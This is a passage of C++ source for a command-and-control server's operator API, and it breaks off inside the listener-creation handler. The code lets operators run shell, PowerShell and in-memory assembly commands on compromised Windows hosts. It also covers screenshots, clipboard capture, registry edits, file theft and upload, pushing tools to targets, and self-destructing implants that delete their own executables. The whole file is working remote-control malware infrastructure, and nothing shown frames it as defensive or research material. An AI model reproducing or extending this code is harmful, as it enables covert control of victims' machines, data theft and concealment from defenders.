#include "api.hpp"

#include <algorithm>
#include <cctype>
#include <chrono>
#include <filesystem>
#include <fstream>
#include <optional>
#include <set>
#include <sstream>
#include <thread>

#include <nlohmann/json.hpp>

#include "auth.hpp"
#include "builder.hpp"
#include "crypto.hpp"
#include "hound/hound_api.hpp"
#include "liveness.hpp"
#include "util.hpp"

namespace rc {
using json = nlohmann::json;

namespace {

constexpr size_t kMaxArgsBytes = 12ull * 1024 * 1024;
constexpr int64_t kMaxPushTotal = 64LL * 1024 * 1024;
constexpr size_t kPushChunk = 512u * 1024u;
constexpr size_t kMaxPushChunkB64 = 900u * 1024u;
constexpr const char* kDefaultToolDir = "C:\\ProgramData\\rc\\tools";

// Worst-case wait for an online agent to claim a task and answer it (beacon
// interval = sleep + jitter, plus a short grace), capped so a stuck request
// still returns.
int64_t beacon_deadline_ms(const Session& s, int64_t grace_ms, int64_t cap_ms) {
  const int64_t interval = static_cast<int64_t>(std::max(s.sleep_s, 1)) *
                           (100 + std::clamp(s.jitter, 0, 90)) / 100 * 1000;
  return now_ms() + std::clamp<int64_t>(interval + grace_ms, grace_ms, cap_ms);
}

// Polls a task until it reaches done/error or the deadline passes; true only
// when the agent reported success before the deadline.
bool wait_task_settled(Store& store, const std::string& task_id, int64_t deadline) {
  for (;;) {
    auto t = store.get_task(task_id);
    if (!t || t->status == "done" || t->status == "error") return t && t->status == "done";
    if (now_ms() >= deadline) return false;
    std::this_thread::sleep_for(std::chrono::milliseconds(50));
  }
}

// Push destinations are absolute drive or UNC paths only: the operator picks
// the exact location on the target, a relative path would resolve against the
// implant's working directory and land somewhere nobody expects.
bool valid_target_path(const std::string& path, std::string& why) {
  if (path.empty() || path.size() > 240) {
    why = "path must be 1..240 characters";
    return false;
  }
  for (const char c : path) {
    if (static_cast<unsigned char>(c) < 0x20) {
      why = "path contains control characters";
      return false;
    }
  }
  const bool drive = path.size() >= 3 && std::isalpha(static_cast<unsigned char>(path[0])) &&
                     path[1] == ':' && (path[2] == '\\' || path[2] == '/');
  const bool unc = path.size() >= 5 && path[0] == '\\' && path[1] == '\\';
  if (!drive && !unc) {
    why = "path must be absolute (X:\\... or \\\\server\\share)";
    return false;
  }
  size_t start = 0;
  for (size_t i = 0; i <= path.size(); ++i) {
    if (i == path.size() || path[i] == '\\' || path[i] == '/') {
      const std::string part = path.substr(start, i - start);
      if (part == "." || part == "..") {
        why = "path must not contain . or .. segments";
        return false;
      }
      start = i + 1;
    }
  }
  return true;
}

std::string basename_of(const std::string& path) {
  const size_t pos = path.find_last_of("/\\");
  return pos == std::string::npos ? path : path.substr(pos + 1);
}

void json_out(httplib::Response& res, const json& j, int status = 200) {
  res.status = status;
  res.set_content(j.dump(), "application/json; charset=utf-8");
}

void err_out(httplib::Response& res, int status, const std::string& msg) {
  json_out(res, {{"error", msg}}, status);
}

json parse_args(const std::string& s) {
  if (s.empty()) return json::object();
  try {
    auto j = json::parse(s);
    return j.is_object() ? j : json::object();
  } catch (...) {
    return json::object();
  }
}

json parse_array(const std::string& s) {
  try {
    auto j = json::parse(s.empty() ? "[]" : s);
    return j.is_array() ? j : json::array();
  } catch (...) {
    return json::array();
  }
}

bool parse_body(const httplib::Request& req, httplib::Response& res, json& out) {
  try {
    out = json::parse(req.body.empty() ? "{}" : req.body);
    if (!out.is_object()) {
      err_out(res, 400, "json object expected");
      return false;
    }
    return true;
  } catch (...) {
    err_out(res, 400, "invalid json body");
    return false;
  }
}

std::string bearer(const httplib::Request& req) {
  const std::string h = req.get_header_value("Authorization");
  if (h.rfind("Bearer ", 0) == 0) return h.substr(7);
  return {};
}

bool operator_auth(const Config& cfg, const httplib::Request& req, httplib::Response& res,
                   std::string& actor) {
  const std::string key = req.get_header_value("X-API-Key");
  if (!cfg.api_key.empty() && !key.empty() && const_time_eq(key, cfg.api_key)) {
    actor = "mcp";
    return true;
  }
  const std::string token = bearer(req);
  if (!token.empty()) {
    if (auto claims = verify_token(cfg, token)) {
      actor = claims->sub;
      return true;
    }
  }
  err_out(res, 401, "unauthorized");
  return false;
}

int int_param(const httplib::Request& req, const char* name, int def, int lo, int hi) {
  if (!req.has_param(name)) return def;
  try {
    return std::clamp(std::stoi(req.get_param_value(name)), lo, hi);
  } catch (...) {
    return def;
  }
}

int64_t i64_param(const httplib::Request& req, const char* name, int64_t def) {
  if (!req.has_param(name)) return def;
  try {
    return std::stoll(req.get_param_value(name));
  } catch (...) {
    return def;
  }
}

std::string str_param(const httplib::Request& req, const char* name) {
  return req.has_param(name) ? req.get_param_value(name) : "";
}

json session_json(const Session& s) {
  const bool online = session_online(s, now_ms());
  return {{"sid", s.sid},
          {"payload_tag", s.payload_tag},
          {"hostname", s.hostname},
          {"username", s.username},
          {"domain", s.domain},
          {"os", s.os},
          {"arch", s.arch},
          {"pid", s.pid},
          {"ppid", s.ppid},
          {"integrity", s.integrity},
          {"ips", parse_array(s.ips)},
          {"transport", s.transport},
          {"sleep", s.sleep_s},
          {"jitter", s.jitter},
          {"first_seen", s.first_seen},
          {"last_seen", s.last_seen},
          {"alive", s.alive},
          {"online", online},
          {"note", s.note}};
}

json listener_json(const Listener& l, bool running) {
  return {{"id", l.id},
          {"name", l.name},
          {"kind", l.kind},
          {"bind_host", l.bind_host},
          {"bind_port", l.bind_port},
          {"callback_host", l.callback_host},
          {"status", l.status},
          {"running", running},
          {"created_at", l.created_at}};
}

json payload_json(const Payload& p) {
  return {{"id", p.id},
          {"tag", p.tag},
          {"name", p.name},
          {"endpoints", parse_array(p.endpoints)},
          {"sleep", p.sleep_s},
          {"jitter", p.jitter},
          {"kill_date", p.kill_date},
          {"tls_verify", p.tls_verify},
          {"hidden_console", p.hidden_console},
          {"password_protected", p.password_protected},
          {"filename", p.filename},
          {"size", p.size},
          {"sha256", p.sha256},
          {"created_by", p.created_by},
          {"created_at", p.created_at},
          {"download", "/api/payloads/" + p.id + "/download"}};
}

json tool_json(const ToolInfo& t) {
  json files = json::array();
  for (const auto& f : t.files) {
    files.push_back({{"rel", f.rel}, {"size", f.size}, {"sha256", f.sha256}});
  }
  return {{"id", t.id},
          {"name", t.name},
          {"description", t.description},
          {"entry", t.entry},
          {"run", t.run},
          {"artifact", t.artifact},
          {"source", t.source},
          {"ref", t.ref},
          {"license", t.license},
          {"size", t.size},
          {"files", files},
          {"available", t.available},
          {"reason", t.reason}};
}

json task_json(const Task& t) {
  json args = parse_args(t.args);
  // Bulk payloads (upload base64, push chunks, mem_exec scripts/assemblies)
  // would otherwise be echoed back on every task poll and swamp the panel; the
  // agent already has them.
  for (const char* key : {"data", "payload"}) {
    auto data = args.find(key);
    if (data != args.end() && data->is_string() &&
        data->get_ref<const std::string&>().size() > 256) {
      const size_t n = data->get_ref<const std::string&>().size();
      *data = "<" + std::to_string(n) + " chars>";
    }
  }
  return {{"id", t.id},
          {"session_id", t.session_id},
          {"type", t.type},
          {"args", args},
          {"status", t.status},
          {"result", t.result},
          {"error", t.error},
          {"created_by", t.created_by},
          {"created_at", t.created_at},
          {"sent_at", t.sent_at},
          {"completed_at", t.completed_at}};
}

bool has_str(const json& args, const char* key, size_t max_len) {
  auto it = args.find(key);
  if (it == args.end() || !it->is_string()) return false;
  const auto s = it->get<std::string>();
  return !s.empty() && s.size() <= max_len;
}

bool opt_str(const json& args, const char* key, size_t max_len) {
  auto it = args.find(key);
  if (it == args.end()) return true;
  if (!it->is_string()) return false;
  return it->get<std::string>().size() <= max_len;
}

bool opt_int(const json& args, const char* key, int64_t lo, int64_t hi) {
  auto it = args.find(key);
  if (it == args.end()) return true;
  if (!it->is_number_integer()) return false;
  const auto v = it->get<int64_t>();
  return v >= lo && v <= hi;
}

// Task surface exposed to the agent. Every entry is validated here so a bad
// operator request never reaches the wire.
bool validate_task(const std::string& type, const json& args, std::string& why) {
  static const std::set<std::string> no_args = {
      "sysinfo",      "whoami", "pwd",     "ps",           "env",
      "drives",       "netstat", "monitors", "clipboard_get", "exit",
      "selfdestruct", "disconnect", "resume", "exploits"};

  if (no_args.count(type)) return true;
  if (type == "screenshot") {
    if (!opt_int(args, "monitor", 0, 31)) {
      why = "screenshot monitor must be an integer display index 0..31";
      return false;
    }
    return true;
  }

  if (type == "shell" || type == "powershell") {
    if (!has_str(args, "cmd", 8192)) {
      why = type + " requires args.cmd (1..8192 bytes)";
      return false;
    }
    if (!opt_int(args, "timeout_ms", 1000, 600000)) {
      why = "timeout_ms out of range";
      return false;
    }
    return true;
  }
  if (type == "exec") {
    if (!has_str(args, "path", 1024)) {
      why = "exec requires args.path";
      return false;
    }
    if (!opt_str(args, "args", 4096) || !opt_int(args, "timeout_ms", 0, 600000)) {
      why = "exec args invalid";
      return false;
    }
    return true;
  }
  if (type == "mem_exec") {
    const std::string mode = args.value("mode", "");
    if (mode != "powershell" && mode != "assembly") {
      why = "mem_exec requires args.mode (powershell|assembly)";
      return false;
    }
    if (!has_str(args, "payload", 4u * 1024u * 1024u)) {
      why = "mem_exec requires args.payload (1..4MB)";
      return false;
    }
    auto list = args.find("args");
    if (list != args.end()) {
      if (!list->is_array() || list->size() > 64) {
        why = "mem_exec args must be an array of up to 64 strings";
        return false;
      }
      size_t total = 0;
      for (const auto& item : *list) {
        if (!item.is_string()) {
          why = "mem_exec args must be strings";
          return false;
        }
        total += item.get_ref<const std::string&>().size();
      }
      if (total > 32768) {
        why = "mem_exec args too large (<= 32KB total)";
        return false;
      }
    }
    if (!opt_int(args, "timeout_ms", 1000, 600000)) {
      why = "mem_exec timeout_ms out of range 1000..600000";
      return false;
    }
    return true;
  }
  if (type == "ls") return opt_str(args, "path", 1024);
  if (type == "lsjson") return opt_str(args, "path", 1024);
  if (type == "push") {
    if (!has_str(args, "path", 1024)) {
      why = "push requires args.path";
      return false;
    }
    if (!has_str(args, "data", kMaxPushChunkB64)) {
      why = "push requires args.data (base64 chunk <= 512KB raw)";
      return false;
    }
    auto off = args.find("offset");
    auto tot = args.find("total");
    if (off == args.end() || !off->is_number_integer() || tot == args.end() ||
        !tot->is_number_integer()) {
      why = "push requires integer args.offset and args.total";
      return false;
    }
    const int64_t offset = off->get<int64_t>();
    const int64_t total = tot->get<int64_t>();
    if (offset < 0 || total <= 0 || total > kMaxPushTotal || offset >= total) {
      why = "push offset/total out of range";
      return false;
    }
    if (args.contains("final") && !args["final"].is_boolean()) {
      why = "push final must be a boolean";
      return false;
    }
    const bool final = args.value("final", false);
    if (final) {
      auto sha = args.find("sha256");
      if (sha == args.end() || !sha->is_string() || sha->get<std::string>().size() != 64) {
        why = "final push chunk requires args.sha256 (64 hex chars)";
        return false;
      }
    } else if (!opt_str(args, "sha256", 64)) {
      why = "push sha256 invalid";
      return false;
    }
    return true;
  }
  if (type == "cat") {
    if (!has_str(args, "path", 1024)) {
      why = "cat requires args.path";
      return false;
    }
    if (!opt_int(args, "max", 1, 4 * 1024 * 1024) || !opt_int(args, "offset", 0, 1ll << 40)) {
      why = "cat max/offset invalid";
      return false;
    }
    return true;
  }
  if (type == "cd") return has_str(args, "path", 1024);
  if (type == "rm") return has_str(args, "path", 1024);
  if (type == "mkdir") return has_str(args, "path", 1024);
  if (type == "mv" || type == "cp") {
    return has_str(args, "from", 1024) && has_str(args, "to", 1024);
  }
  if (type == "download") {
    if (!has_str(args, "path", 1024)) {
      why = "download requires args.path";
      return false;
    }
    if (!opt_int(args, "offset", 0, 1ll << 40) ||
        !opt_int(args, "len", 1, 4 * 1024 * 1024)) {
      why = "download offset/len invalid";
      return false;
    }
    return true;
  }
  if (type == "upload") {
    if (!has_str(args, "path", 1024)) {
      why = "upload requires args.path";
      return false;
    }
    if (!has_str(args, "data", 8 * 1024 * 1024)) {
      why = "upload requires args.data (base64, <=8MB)";
      return false;
    }
    if (!opt_int(args, "offset", 0, 1ll << 40) || !opt_int(args, "append", 0, 1)) {
      why = "upload offset/append invalid";
      return false;
    }
    return true;
  }
  if (type == "kill") {
    if (!args.contains("pid") || !args["pid"].is_number_integer()) {
      why = "kill requires args.pid";
      return false;
    }
    return true;
  }
  if (type == "clipboard_set") return has_str(args, "data", 1024 * 1024);
  if (type == "sleep") {
    if (!args.contains("seconds") || !args["seconds"].is_number_integer()) {
      why = "sleep requires args.seconds";
      return false;
    }
    const auto s = args["seconds"].get<int64_t>();
    if (s < 1 || s > 3600) {
      why = "seconds out of range 1..3600";
      return false;
    }
    return opt_int(args, "jitter", 0, 90);
  }
  if (type == "killdate") {
    if (!args.contains("ts") || !args["ts"].is_number_integer()) {
      why = "killdate requires args.ts (epoch ms, 0 clears)";
      return false;
    }
    return true;
  }
  if (type == "reg") {
    const std::string op = args.value("op", "");
    if (op != "query" && op != "set" && op != "delete") {
      why = "reg requires args.op in {query,set,delete}";
      return false;
    }
    if (!has_str(args, "hive", 32) || !has_str(args, "key", 1024)) {
      why = "reg requires args.hive and args.key";
      return false;
    }
    if (op == "set" && (!args.contains("data") || !args["data"].is_string())) {
      why = "reg set requires args.data";
      return false;
    }
    return true;
  }

  why = "unsupported task type";
  return false;
}

}  // namespace

void register_routes(httplib::Server& svr, const Config& cfg, Store& store,
                     BeaconEngine& engine, ListenerManager& listeners,
                     TerminalHub& terminal, hound::HoundService& hound) {
  svr.set_pre_routing_handler([&cfg](const httplib::Request& req, httplib::Response& res) {
    if (cfg.dev_cors) {
      res.set_header("Access-Control-Allow-Origin", "*");
      res.set_header("Access-Control-Allow-Headers",
                     "Authorization, Content-Type, X-API-Key");
      res.set_header("Access-Control-Allow-Methods", "GET, POST, PATCH, DELETE, OPTIONS");
      if (req.method == "OPTIONS") {
        res.status = 204;
        return httplib::Server::HandlerResponse::Handled;
      }
    }
    return httplib::Server::HandlerResponse::Unhandled;
  });

  // ------------------------------------------------------------- public
  svr.Get("/api/health", [](const httplib::Request&, httplib::Response& res) {
    json_out(res, {{"ok", true},
                   {"service", "c2-core"},
                   {"version", "0.1.0"},
                   {"time", now_ms()}});
  });

  svr.Post("/api/auth/login", [&](const httplib::Request& req, httplib::Response& res) {
    json b;
    if (!parse_body(req, res, b)) return;
    const std::string user = b.value("username", "");
    const std::string pass = b.value("password", "");
    const bool ok_user = const_time_eq(user, cfg.admin_user);
    const bool ok_pass = const_time_eq(pass, cfg.admin_pass);
    if (!ok_user || !ok_pass) {
      store.add_event("anonymous", "login_failed",
                      "ip=" + req.remote_addr + " user=" + user.substr(0, 64));
      err_out(res, 401, "invalid credentials");
      return;
    }
    const std::string token = sign_token(cfg, cfg.admin_user);
    store.add_event(cfg.admin_user, "login", "ip=" + req.remote_addr);
    json_out(res, {{"token", token}, {"user", cfg.admin_user}, {"expires_in", 43200}});
  });

  // ---------------------------------------------------------- operator
  svr.Get("/api/me", [&](const httplib::Request& req, httplib::Response& res) {
    std::string actor;
    if (!operator_auth(cfg, req, res, actor)) return;
    json_out(res, {{"user", actor}});
  });

  // ---- sessions ----
  svr.Get("/api/sessions", [&](const httplib::Request& req, httplib::Response& res) {
    std::string actor;
    if (!operator_auth(cfg, req, res, actor)) return;
    json arr = json::array();
    for (const auto& s : store.list_sessions()) arr.push_back(session_json(s));
    json_out(res, {{"sessions", arr}, {"count", arr.size()}});
  });

  svr.Get(R"(/api/sessions/([^/]+))", [&](const httplib::Request& req,
                                          httplib::Response& res) {
    std::string actor;
    if (!operator_auth(cfg, req, res, actor)) return;
    auto s = store.get_session(req.matches[1]);
    if (!s) {
      err_out(res, 404, "session not found");
      return;
    }
    json_out(res, {{"session", session_json(*s)}});
  });

  svr.Patch(R"(/api/sessions/([^/]+))", [&](const httplib::Request& req,
                                            httplib::Response& res) {
    std::string actor;
    if (!operator_auth(cfg, req, res, actor)) return;
    const std::string sid = req.matches[1];
    auto s = store.get_session(sid);
    if (!s) {
      err_out(res, 404, "session not found");
      return;
    }
    json b;
    if (!parse_body(req, res, b)) return;

    int sleep_s = s->sleep_s;
    int jitter = s->jitter;
    if (b.contains("sleep")) {
      if (!b["sleep"].is_number_integer()) return err_out(res, 400, "sleep must be int");
      sleep_s = b["sleep"].get<int>();
    }
    if (b.contains("jitter")) {
      if (!b["jitter"].is_number_integer()) return err_out(res, 400, "jitter must be int");
      jitter = b["jitter"].get<int>();
    }
    if (sleep_s < 1 || sleep_s > 3600) return err_out(res, 400, "sleep 1..3600");
    if (jitter < 0 || jitter > 90) return err_out(res, 400, "jitter 0..90");

    store.set_session_config(sid, sleep_s, jitter);
    bool agent_killed = false;
    bool restarted = false;
    if (b.contains("alive")) {
      if (!b["alive"].is_boolean()) return err_out(res, 400, "alive must be bool");
      const bool alive = b["alive"].get<bool>();
      const bool online = session_online(*s, now_ms());
      if (!alive) {
        // Disconnect kills the running agent: the disconnect task makes it
        // schedule deletion of its own executable and exit, leaving no process
        // and no connection on the target. A live agent may be between
        // beacons, so wait up to one worst-case interval for the ack. The
        // session record stays, locked, until it is removed or revived.
        if (online) {
          auto task = store.enqueue_task(sid, "disconnect", "{}", actor);
          engine.notify();
          agent_killed =
              wait_task_settled(store, task.id, beacon_deadline_ms(*s, 2500, 20000));
        }
        store.set_session_alive(sid, false);
        store.add_event(actor, "session_disconnect",
                        "sid=" + sid +
                            (online ? (agent_killed ? " agent_killed=ok"
                                                    : " agent_killed=timeout")
                                    : ""));
      } else {
        // Reconnect on a live session restarts the agent in place: the agent
        // is told to spawn a fresh `--resume <sid>` process, which re-HELLOs
        // as this same session and replaces the old process. On a locked or
        // offline record there is nothing to signal; re-arming the switch lets
        // the next check-in (rerun of the same payload on the target) revive
        // the record under the same session id.
        const bool was_online = online;
        const int old_pid = s->pid;
        store.set_session_alive(sid, true);
        // A locked or offline record has no live agent yet; its old last_seen
        // must not make the re-armed record look online until a real beacon
        // arrives.
        if (!was_online) store.set_session_last_seen(sid, now_ms() - kSessionOfflineMs - 1);
        if (was_online) {
          auto task = store.enqueue_task(sid, "resume", "{}", actor);
          engine.notify();
          // The restart is confirmed only when the session shows the new pid
          // from the resumed process's HELLO.
          const int64_t deadline = beacon_deadline_ms(*s, 2500, 20000);
          for (;;) {
            auto t = store.get_task(task.id);
            if (t && t->status == "error") break;
            auto fresh = store.get_session(sid);
            if (fresh && fresh->alive && fresh->pid != old_pid &&
                session_online(*fresh, now_ms())) {
              restarted = true;
              break;
            }
            if (now_ms() >= deadline) break;
            std::this_thread::sleep_for(std::chrono::milliseconds(50));
          }
        }
        store.add_event(actor, "session_reconnect",
                        "sid=" + sid +
                            (was_online ? (restarted ? " restarted=ok"
                                                     : " restarted=timeout")
                                        : " rearmed=ok"));
      }
    }
    if (b.contains("note")) {
      if (!b["note"].is_string() || b["note"].get<std::string>().size() > 512) {
        return err_out(res, 400, "note invalid");
      }
      store.set_session_note(sid, b["note"].get<std::string>());
    }
    store.add_event(actor, "session_config",
                    "sid=" + sid + " sleep=" + std::to_string(sleep_s) +
                        " jitter=" + std::to_string(jitter));
    auto fresh = store.get_session(sid);
    if (!fresh) return err_out(res, 404, "session vanished");
    json_out(res, {{"session", session_json(*fresh)},
                   {"agent_killed", agent_killed},
                   {"restarted", restarted}});
  });

  svr.Delete(R"(/api/sessions/([^/]+))", [&](const httplib::Request& req,
                                                httplib::Response& res) {
    std::string actor;
    if (!operator_auth(cfg, req, res, actor)) return;
    const std::string sid = req.matches[1];
    auto s = store.get_session(sid);
    if (!s) return err_out(res, 404, "session not found");
    const bool online = session_online(*s, now_ms());
    bool delivered = false;
    if (online) {
      // A live agent is told to terminate and delete its own executable before
      // the record disappears: the task can only be delivered and answered
      // while the session still exists, so hold the request for up to one
      // worst-case beacon interval plus a short grace.
      auto task = store.enqueue_task(sid, "selfdestruct", "{}", actor);
      engine.notify();
      delivered =
          wait_task_settled(store, task.id, beacon_deadline_ms(*s, 2500, 20000));
    }
    // Offline or disconnected (alive=false) records have no running agent:
    // disconnect already killed it and removed its executable.
    store.delete_session(sid);
    terminal.forget(sid);
    store.add_event(actor, "session_remove",
                    "sid=" + sid + " host=" + s->hostname +
                        (online ? (delivered ? " self_destruct=ok"
                                             : " self_destruct=timeout")
                                : ""));
    json_out(res, {{"ok", true}, {"self_destruct", online}, {"delivered", delivered}});
  });

  // ---- terminal ----
  svr.Get(R"(/api/sessions/([^/]+)/terminal/stream)",
          [&](const httplib::Request& req, httplib::Response& res) {
            std::string actor;
            if (!operator_auth(cfg, req, res, actor)) return;
            const std::string sid = req.matches[1];
            if (!store.get_session(sid)) return err_out(res, 404, "session not found");
            const int64_t from = i64_param(req, "from", 0);
            const int64_t epoch = i64_param(req, "epoch", 0);
            const int wait_ms = int_param(req, "wait_ms", 15000, 0, 15000);
            json out;
            std::string err;
            if (!terminal.stream(sid, from, epoch, wait_ms, out, err)) {
              return err_out(res, 400, err);
            }
            json_out(res, out);
          });

  svr.Post(R"(/api/sessions/([^/]+)/terminal)",
           [&](const httplib::Request& req, httplib::Response& res) {
             std::string actor;
             if (!operator_auth(cfg, req, res, actor)) return;
             const std::string sid = req.matches[1];
             if (!store.get_session(sid)) return err_out(res, 404, "session not found");
             json b;
             if (!parse_body(req, res, b)) return;
             const std::string action = b.value("action", "");
             if (action == "open") {
               std::string shell = "cmd";
               if (b.contains("shell")) {
                 if (!b["shell"].is_string()) return err_out(res, 400, "shell must be a string");
                 shell = b["shell"].get<std::string>();
               }
               if (shell != "cmd" && shell != "powershell") {
                 return err_out(res, 400, "shell must be cmd or powershell");
               }
               auto int_field = [&](const char* key, int def, bool& ok) {
                 auto it = b.find(key);
                 if (it == b.end()) return def;
                 if (!it->is_number_integer()) {
                   ok = false;
                   return def;
                 }
                 try {
                   return it->get<int>();
                 } catch (...) {
                   ok = false;
                   return def;
                 }
               };
               bool ok = true;
               const int cols = int_field("cols", 100, ok);
               const int rows = int_field("rows", 30, ok);
               if (!ok) return err_out(res, 400, "cols and rows must be integers");
               json term;
               std::string err;
               if (!terminal.open(sid, shell, cols, rows, term, err)) {
                 return err_out(res, 400, err);
               }
               json_out(res, {{"ok", true}, {"terminal", term}});
               return;
             }
             if (action == "input") {
               if (!b.contains("data") || !b["data"].is_string()) {
                 return err_out(res, 400, "data must be a base64 string");
               }
               const std::string enc = b["data"].get<std::string>();
               if (enc.size() > 512u * 1024u) {
                 return err_out(res, 413, "input chunk too large");
               }
               std::string raw;
               if (!enc.empty() && !base64_decode(enc, raw)) {
                 return err_out(res, 400, "data must be base64");
               }
               std::string err;
               if (!terminal.input(sid, raw, err)) return err_out(res, 400, err);
               json_out(res, {{"ok", true}});
               return;
             }
             if (action == "resize") {
               if (!b.contains("cols") || !b.contains("rows") ||
                   !b["cols"].is_number_integer() || !b["rows"].is_number_integer()) {
                 return err_out(res, 400, "cols and rows must be integers");
               }
               int cols = 0;
               int rows = 0;
               try {
                 cols = b["cols"].get<int>();
                 rows = b["rows"].get<int>();
               } catch (...) {
                 return err_out(res, 400, "cols and rows must be integers");
               }
               std::string err;
               if (!terminal.resize(sid, cols, rows, err)) return err_out(res, 400, err);
               json_out(res, {{"ok", true}});
               return;
             }
             if (action == "close") {
               std::string err;
               if (!terminal.close_terminal(sid, err)) return err_out(res, 400, err);
               json_out(res, {{"ok", true}});
               return;
             }
             err_out(res, 400, "unknown action");
           });

  svr.Get(R"(/api/sessions/([^/]+)/terminal)",
          [&](const httplib::Request& req, httplib::Response& res) {
            std::string actor;
            if (!operator_auth(cfg, req, res, actor)) return;
            const std::string sid = req.matches[1];
            if (!store.get_session(sid)) return err_out(res, 404, "session not found");
            json term;
            std::string err;
            if (!terminal.snapshot(sid, term, err)) return err_out(res, 400, err);
            json_out(res, {{"terminal", term}});
          });

  // ---- tasks ----
  svr.Post(R"(/api/sessions/([^/]+)/tasks)",
           [&](const httplib::Request& req, httplib::Response& res) {
             std::string actor;
             if (!operator_auth(cfg, req, res, actor)) return;
             const std::string sid = req.matches[1];
             auto s = store.get_session(sid);
             if (!s) {
               err_out(res, 404, "session not found");
               return;
             }
             json b;
             if (!parse_body(req, res, b)) return;
             const std::string type = b.value("type", "");
             json args = b.value("args", json::object());
             if (!args.is_object()) return err_out(res, 400, "args must be an object");
             if (args.dump().size() > kMaxArgsBytes) return err_out(res, 413, "args too large");

             std::string why;
             if (!validate_task(type, args, why)) return err_out(res, 400, why);

             auto t = store.enqueue_task(sid, type, args.dump(), actor);
             store.add_event(actor, "queue_task",
                             "sid=" + sid + " task=" + t.id + " type=" + type);
             engine.notify();
             json_out(res, {{"task", task_json(t)}}, 201);
           });

  svr.Get("/api/tasks", [&](const httplib::Request& req, httplib::Response& res) {
    std::string actor;
    if (!operator_auth(cfg, req, res, actor)) return;
    const std::string sid = str_param(req, "session_id");
    const int limit = int_param(req, "limit", 200, 1, 1000);
    json arr = json::array();
    for (const auto& t : store.list_tasks(sid, limit)) arr.push_back(task_json(t));
    json_out(res, {{"tasks", arr}});
  });

  svr.Get(R"(/api/tasks/([^/]+))", [&](const httplib::Request& req,
                                       httplib::Response& res) {
    std::string actor;
    if (!operator_auth(cfg, req, res, actor)) return;
    auto t = store.get_task(req.matches[1]);
    if (!t) {
      err_out(res, 404, "task not found");
      return;
    }
    json_out(res, {{"task", task_json(*t)}});
  });

  // ---- on-demand tool push ----
  // Streams the tool's artifact to a live session as a run of `push` chunk
  // tasks. Chunks are FIFO-ordered by the queue, each lands at its explicit
  // offset, and the last one re-reads the file on the target to verify sha256.
  svr.Post(R"(/api/sessions/([^/]+)/push-tool)",
           [&](const httplib::Request& req, httplib::Response& res) {
             std::string actor;
             if (!operator_auth(cfg, req, res, actor)) return;
             const std::string sid = req.matches[1];
             auto sess = store.get_session(sid);
             if (!sess) return err_out(res, 404, "session not found");

             json b;
             if (!parse_body(req, res, b)) return;
             const std::string tool_id = b.value("tool", "");
             if (tool_id.empty()) return err_out(res, 400, "tool required");

             auto tool = scan_tool(cfg.tools_dir, tool_id);
             if (!tool) return err_out(res, 404, "tool not found: " + tool_id);
             if (!tool->available) {
               return err_out(res, 400, "tool " + tool_id + " is not usable: " + tool->reason);
             }

             std::string path;
             if (b.contains("path") && !b["path"].is_null()) {
               if (!b["path"].is_string()) return err_out(res, 400, "path must be a string");
               path = b["path"].get<std::string>();
             }
             const std::string leaf = basename_of(tool->artifact);
             if (path.empty()) {
               path = std::string(kDefaultToolDir) + "\\" + leaf;
             } else if (path.back() == '\\' || path.back() == '/') {
               path += leaf;
             }
             std::string why;
             if (!valid_target_path(path, why)) return err_out(res, 400, why);
             if (path.size() > 240) return err_out(res, 400, "path must be <= 240 characters");

             std::string bytes;
             std::string rerr;
             if (!read_tool_artifact(cfg.tools_dir, *tool, bytes, rerr)) {
               return err_out(res, 400, "tool " + tool_id + " is not usable: " + rerr);
             }
             if (bytes.size() > static_cast<size_t>(kMaxPushTotal)) {
               return err_out(res, 413, "artifact exceeds the 64 MB push limit");
             }

             const std::string digest = sha256_hex(bytes);
             const size_t total = bytes.size();
             const size_t chunks = (total + kPushChunk - 1) / kPushChunk;
             // Chunk data goes to task_blobs; the task row carries only small
             // metadata so task listings stay fast while a big tool streams.
             std::vector<std::string> metas;
             std::vector<std::string> blobs;
             metas.reserve(chunks);
             blobs.reserve(chunks);
             for (size_t i = 0; i < chunks; ++i) {
               const size_t off = i * kPushChunk;
               const size_t len = std::min(kPushChunk, total - off);
               metas.push_back(json({{"path", path},
                                     {"offset", static_cast<int64_t>(off)},
                                     {"total", static_cast<int64_t>(total)},
                                     {"final", i + 1 == chunks},
                                     {"sha256", digest}})
                                   .dump());
               blobs.push_back(base64_encode(bytes.substr(off, len)));
             }
             std::vector<std::string> task_ids;
             try {
               task_ids = store.enqueue_push_chunks(sid, actor, metas, blobs);
             } catch (const std::exception& e) {
               return err_out(res, 500, std::string("could not queue push: ") + e.what());
             }
             json ids = json::array();
             for (const auto& id : task_ids) ids.push_back(id);
             engine.notify();
             store.add_event(actor, "push_tool",
                             "sid=" + sid + " tool=" + tool_id + " path=" + path + " bytes=" +
                                 std::to_string(total) + " chunks=" +
                                 std::to_string(chunks) +
                                 " first_task=" + task_ids.front());
             json_out(res,
                      {{"ok", true},
                       {"push",
                        {{"sid", sid},
                         {"tool", tool_id},
                         {"name", tool->name},
                         {"path", path},
                         {"size", static_cast<int64_t>(total)},
                         {"sha256", digest},
                         {"chunks", static_cast<int64_t>(chunks)},
                         {"task_ids", ids},
                         {"first_task", task_ids.front()},
                         {"last_task", task_ids.back()}}}},
                      201);
           });

  // ---- listeners ----
  svr.Get("/api/listeners", [&](const httplib::Request& req, httplib::Response& res) {
    std::string actor;
    if (!operator_auth(cfg, req, res, actor)) return;
    json arr = json::array();
    for (const auto& l : store.list_listeners()) {
      arr.push_back(listener_json(l, listeners.is_running(l.id)));
    }
    json_out(res, {{"listeners", arr}});
  });

  svr.Post("/api/listeners", [&](const httplib::Request& req, httplib::Response& res) {
    std::string actor;
    if (!operator_auth(cfg, req, res, actor)) return;
    json b;
    if (!parse_body(req, res, b)) return;

    const std::string name = b.value("name", "");
    const std::string kind = b.value("kind", "");
    const std::string bind_host = b.value("bind_host", "0.0.0.0");
    const std::string callback = b.value("callback_host", "");
    if (name.empty() || name.size() > 64) return err_out(res, 400, "name required (<=64)");
    if (kind != "tls" && kind != "tcp") return err_out(res, 400, "kind must be tls or tcp");
    if (!b.contains("bind_port") || !b["bind_port"].is_number_integer()) {
      return err_out(res, 400, "bind_port required");
    }
    const int port = b["bind_port"].get<int>();
    if (port < 1 || port > 65535) return err_out(res, 400, "bind_port 1..65535");

    auto l = store.create_listener(name, kind, bind_host.empty() ? "0.0.0.0" : bind_host,
                                   port, callback);
    store.add_event(actor, "listener_create", l.id + " " + kind + " :" + std::to_string(port));

    if (b.value("autostart", true)) {
      std::string err;
      if (!listeners.start(l.id, err)) {
        auto failed = store.get_listener(l.id);
        return json_out(res,
                        {{"listener", listener_json(failed ? *failed : l, false)},
                         {"warning", "created but not started: " + err}},
                        201);
      }
